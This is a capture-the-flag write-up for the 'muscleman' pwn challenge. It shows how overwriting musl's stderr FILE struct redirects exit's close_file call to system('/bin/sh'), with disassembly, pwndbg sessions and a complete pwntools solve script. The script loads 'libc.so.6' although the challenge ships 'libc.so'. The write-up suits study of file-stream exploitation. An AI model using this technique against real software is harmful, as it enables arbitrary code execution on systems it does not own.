---
title: "muscleman"
author: "s0g3king"
date: 2026-12-19
categories: ["Pwn", "Backdoor CTF 2026"]
tags: ["musl", "fsop", "stderr", "file struct", "exit handlers"]
partial_solve: false
used_ai: false
---

## Challenge

Given: `chall`, `libc.so` (musl), and `nc HOST PORT`.

## Recon

The binary uses its own `libc.so` as the program interpreter, so it's a
**musl** challenge (musl's libc is also its dynamic loader):

```
$ file chall
chall: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./libc.so, with debug_info, not stripped
```

```
pwndbg> checksec
File:     chall
Arch:     amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
Debuginfo:  Yes
```

All protections are on, but `main` is tiny:

```c
undefined8 main(void)
{
  long in_FS_OFFSET;
  char buf [4104];
  long canary;

  canary = *(long *)(in_FS_OFFSET + 0x28);
  religious_buffering();
  puts("GO GO GO GO ");
  printf("%p",puts);
  fgets(buf,0xff,(FILE *)0x0);
  memcpy((void *)0x0,buf,0x100);
  if (canary != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return 0;
}
```

Two things stand out:

1. It prints the address of `puts`, so we get a free libc leak and can work
   out the musl base.
2. Ghidra shows the `fgets` stream and the `memcpy` destination as `0x0`. Those
   are just the unresolved `stdin`/`stderr` GOT entries, so `fgets` reads from
   `stdin` and `memcpy` copies our input somewhere. Ghidra doesn't say where.

### Where does the `memcpy` write?

The disassembly makes it clearer. `rdi` for the `memcpy` is loaded from the
`stderr` GOT slot:

```
pwndbg> disass main
   ...
   0x0000000000001272 <+116>:	call   0x1030 <fgets@plt>
   0x0000000000001277 <+121>:	mov    rax,QWORD PTR [rip+0x2b32]        # 0x3db0 <stderr>
   0x000000000000127e <+128>:	lea    rcx,[rbp-0x1010]
   0x0000000000001285 <+135>:	mov    edx,0x100
   0x000000000000128a <+140>:	mov    rsi,rcx
   0x000000000000128d <+143>:	mov    rdi,rax
   0x0000000000001290 <+146>:	call   0x1040 <memcpy@plt>
   ...
```

Breaking on the call confirms it. The destination is musl's
`__stderr_FILE`:

```
pwndbg> break *main+146
pwndbg> r
GO GO GO GO
0x7ffff7fac0cd
Breakpoint 1, 0x0000555555555290 in main ()
pwndbg> x/gx $rdi
0x7ffff7ffb0e0 <__stderr_FILE>:	0x0000000000000045
pwndbg> p stderr
$1 = (FILE * const) 0x7ffff7ffb0e0 <__stderr_FILE>
```

So we fully control the first 0x100 bytes of the `stderr` `FILE` struct.
(`fgets` only reads 0xfe bytes, so the last two copied bytes come from the
stack, but they don't matter here.) This is what it looks like before we
overwrite it:

```
pwndbg> p *(struct _IO_FILE *)stderr
$2 = {
  flags = 69,
  rpos = 0x0,
  rend = 0x0,
  close = 0x7ffff7fa898a <__stdio_close>,
  wend = 0x0,
  wpos = 0x0,
  mustbezero_1 = 0x0,
  wbase = 0x0,
  read = 0x0,
  write = 0x7ffff7fa8b0f <__stdio_write>,
  seek = 0x7ffff7fa8b03 <__stdio_seek>,
  buf = 0x7ffff7ffdef8 <p> "",
  buf_size = 0,
  prev = 0x0,
  next = 0x0,
  fd = 2,
  ...
  lock = -1,
  ...
}
```

The struct holds function pointers (`close`, `read`, `write`, `seek`), so this
is FSOP. Here is the layout with offsets:

```
pwndbg> dt "struct _IO_FILE"
+0x0000 flags                : unsigned int
+0x0008 rpos                 : unsigned char *
+0x0010 rend                 : unsigned char *
+0x0018 close                : int (*)(FILE *)
+0x0020 wend                 : unsigned char *
+0x0028 wpos                 : unsigned char *
+0x0030 mustbezero_1         : unsigned char *
+0x0038 wbase                : unsigned char *
+0x0040 read                 : size_t (*)(FILE *, unsigned char *, size_t)
+0x0048 write                : size_t (*)(FILE *, const unsigned char *, size_t)
+0x0050 seek                 : off_t (*)(FILE *, off_t, int)
+0x0058 buf                  : unsigned char *
+0x0060 buf_size             : size_t
+0x0068 prev                 : FILE *
+0x0070 next                 : FILE *
+0x0078 fd                   : int
...
+0x008c lock                 : int
...
```

### What uses `stderr` after the write?

Usually with FSOP, there are some calls like `exit`, or `write` / `read`. In `main` there was nothing like that.
Checking the backtrace, I saw a suspicious function, `libc_start_main_stage2`:

```
pwndbg> disass libc_start_main_stage2
Dump of assembler code for function libc_start_main_stage2:
   0x00007ffff7f71cb6 <+0>:	endbr64
   0x00007ffff7f71cba <+4>:	push   r13
   0x00007ffff7f71cbc <+6>:	movsxd rax,esi
   0x00007ffff7f71cbf <+9>:	push   r12
   0x00007ffff7f71cc1 <+11>:	lea    r13,[rdx+rax*8+0x8]
   0x00007ffff7f71cc6 <+16>:	mov    r12,rdx
   0x00007ffff7f71cc9 <+19>:	push   rbp
   0x00007ffff7f71cca <+20>:	mov    rbp,rax
   0x00007ffff7f71ccd <+23>:	push   rbx
   0x00007ffff7f71cce <+24>:	mov    rbx,rdi
   0x00007ffff7f71cd1 <+27>:	sub    rsp,0x8
   0x00007ffff7f71cd5 <+31>:	call   0x7ffff7fc0926 <__libc_start_init>
   0x00007ffff7f71cda <+36>:	mov    edi,ebp
   0x00007ffff7f71cdc <+38>:	mov    rdx,r13
   0x00007ffff7f71cdf <+41>:	mov    rsi,r12
   0x00007ffff7f71ce2 <+44>:	call   rbx                  ; main(argc, argv, envp)
   0x00007ffff7f71ce4 <+46>:	mov    edi,eax
   0x00007ffff7f71ce6 <+48>:	call   0x7ffff7f69087 <exit> ; exit(main's return value)
End of assembler dump.
```

It's a small wrapper that calls `main` and then calls `exit` with its return
value. `exit` flushes and closes every stdio stream, so it will use our
corrupted `stderr`.

### Following `exit` down to the stream

```
pwndbg> disass exit
   ...
   0x00007ffff7f690b9 <+50>:	call   0x7ffff7f723c9 <__funcs_on_exit>
   0x00007ffff7f690be <+55>:	call   0x7ffff7fc077a <__libc_exit_fini>
   0x00007ffff7f690c3 <+60>:	xor    eax,eax
   0x00007ffff7f690c5 <+62>:	call   0x7ffff7fa8a01 <__stdio_exit>
   0x00007ffff7f690ca <+67>:	mov    edi,ebp
   0x00007ffff7f690cc <+69>:	call   0x7ffff7f7223c <_Exit>
```

`__stdio_exit` walks the open-file list, then calls `close_file` on stdin,
stdout and finally stderr:

```
pwndbg> disass __stdio_exit
   ...
   0x00007ffff7fa8a21 <+32>:	mov    rdi,QWORD PTR [rip+0x529e0]        # 0x7ffff7ffb408 <__stdin_used>
   0x00007ffff7fa8a28 <+39>:	call   0x7ffff7fa89b1 <close_file>
   0x00007ffff7fa8a2d <+44>:	mov    rdi,QWORD PTR [rip+0x529dc]        # 0x7ffff7ffb410 <__stdout_used>
   0x00007ffff7fa8a34 <+51>:	call   0x7ffff7fa89b1 <close_file>
   0x00007ffff7fa8a39 <+56>:	mov    rdi,QWORD PTR [rip+0x529c0]        # 0x7ffff7ffb400 <__stderr_used>
   0x00007ffff7fa8a40 <+63>:	pop    rbx
   0x00007ffff7fa8a41 <+64>:	jmp    0x7ffff7fa89b1 <close_file>
```

`close_file` is where the stream gets used:

```
pwndbg> disass close_file
   0x00007ffff7fa89b1 <+0>:	test   rdi,rdi
   0x00007ffff7fa89b4 <+3>:	je     0x7ffff7fa8a00 <close_file+79>
   0x00007ffff7fa89b6 <+5>:	push   rbp
   0x00007ffff7fa89b7 <+6>:	mov    eax,DWORD PTR [rdi+0x8c]       ; f->lock
   0x00007ffff7fa89bd <+12>:	mov    rbp,rdi
   0x00007ffff7fa89c0 <+15>:	test   eax,eax
   0x00007ffff7fa89c2 <+17>:	jns    0x7ffff7fa89f7 <close_file+70> ; lock >= 0 -> __lockfile(f)
   0x00007ffff7fa89c4 <+19>:	mov    rax,QWORD PTR [rbp+0x38]       ; f->wbase
   0x00007ffff7fa89c8 <+23>:	cmp    QWORD PTR [rbp+0x28],rax       ; f->wpos == f->wbase ?
   0x00007ffff7fa89cc <+27>:	je     0x7ffff7fa89d8 <close_file+39>
   0x00007ffff7fa89ce <+29>:	xor    edx,edx
   0x00007ffff7fa89d0 <+31>:	xor    esi,esi
   0x00007ffff7fa89d2 <+33>:	mov    rdi,rbp                        ; rdi = f
   0x00007ffff7fa89d5 <+36>:	call   QWORD PTR [rbp+0x48]           ; f->write(f, 0, 0)
   0x00007ffff7fa89d8 <+39>:	mov    rsi,QWORD PTR [rbp+0x8]
   ...
```

This is musl's `close_file` from `src/stdio/__stdio_exit.c`:

```c
static void close_file(FILE *f)
{
	if (!f) return;
	FFINALLOCK(f);
	if (f->wpos != f->wbase) f->write(f, 0, 0);
	if (f->rpos != f->rend) f->seek(f, f->rpos-f->rend, SEEK_CUR);
}
```

If `wpos != wbase`, it calls `f->write(f, 0, 0)`. The first argument is the
`FILE *` itself, so `rdi` points at the start of our struct, which is the
`flags` field.

## Exploit

The plan:

- Set `write` (`+0x48`) to `system`.
- Set `wbase` (`+0x38`) to `1`. `wpos` (`+0x28`) stays `0`, so
  `wpos != wbase` and the `write` call runs.
- Put `"/bin/sh\x00"` in `flags` (`+0x00`). `rdi` points to the start of the
  struct, so the call becomes `system("/bin/sh")`.

Everything else can be zero. With `lock = 0`, `close_file` takes the
`__lockfile` branch first, which grabs the free lock and continues. `rpos ==
rend == 0`, so the `seek` call is skipped (we never reach it anyway).

Here is the struct right after the `memcpy` with the payload:

```
pwndbg> break *main+151
pwndbg> r < payload
pwndbg> p *(struct _IO_FILE *)stderr
$1 = {
  flags = 1852400175,            // "/bin" as an int
  rpos = 0x0,
  rend = 0x0,
  close = 0x0,
  wend = 0x0,
  wpos = 0x0,
  mustbezero_1 = 0x0,
  wbase = 0x1 <error: Cannot access memory at address 0x1>,
  read = 0x0,
  write = 0x7ffff7f9e55a <system>,
  seek = 0x0,
  ...
}
```

And here it is reaching `system` through `exit`:

```
pwndbg> break *close_file+36
pwndbg> break *system
pwndbg> c
Breakpoint 2, 0x00007ffff7fa89d5 in close_file (f=0x7ffff7ffb0e0 <__stderr_FILE>) at src/stdio/__stdio_exit.c:12
pwndbg> bt
#0  0x00007ffff7fa89d5 in close_file (f=0x7ffff7ffb0e0 <__stderr_FILE>) at src/stdio/__stdio_exit.c:12
#1  0x00007ffff7f690ca in exit (code=0) at src/exit/exit.c:45
#2  0x00007ffff7f71ceb in libc_start_main_stage2 (main=0x5555555551fe <main>, argc=1, argv=0x7fffffffda08) at src/env/__libc_start_main.c:95
#3  0x00005555555550a6 in _start ()
pwndbg> x/i $rip
=> 0x7ffff7fa89d5 <close_file+36>:	call   QWORD PTR [rbp+0x48]
pwndbg> x/gx $rbp+0x28
0x7ffff7ffb108 <__stderr_FILE+40>:	0x0000000000000000      // wpos
pwndbg> x/gx $rbp+0x38
0x7ffff7ffb118 <__stderr_FILE+56>:	0x0000000000000001      // wbase
pwndbg> x/gx $rbp+0x48
0x7ffff7ffb128 <__stderr_FILE+72>:	0x00007ffff7f9e55a      // write -> system
pwndbg> c
Breakpoint 3, system (cmd=0x7ffff7ffb0e0 <__stderr_FILE> "/bin/sh") at src/process/system.c:12
pwndbg> x/s $rdi
0x7ffff7ffb0e0 <__stderr_FILE>:	"/bin/sh"
```

### Solve script

```python
#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF("./chall")
libc = ELF("./libc.so.6")

IP = "HOST"
PORT = 1337

def conn():
    if args.REMOTE:
        return remote(IP, PORT)
    return process(elf.path)

def main():
    p = conn()

    p.recvline()                                   # "GO GO GO GO "
    puts_addr = int(p.recvrepeat(1), 16)           # printf("%p", puts)
    log.info(f"puts: {hex(puts_addr)}")
    libc.address = puts_addr - libc.symbols["puts"]

    # memcpy(stderr, buf, 0x100) -> we overwrite musl's __stderr_FILE
    payload = bytearray(0x100)
    payload[0:0x8]     = b"/bin/sh\x00"                 # flags  -> rdi of f->write(f, 0, 0)
    payload[0x38:0x40] = p64(1)                         # wbase  != wpos (0) -> write is called
    payload[0x48:0x50] = p64(libc.symbols["system"])    # write  -> system

    p.sendline(bytes(payload))
    p.interactive()

if __name__ == "__main__":
    main()
```
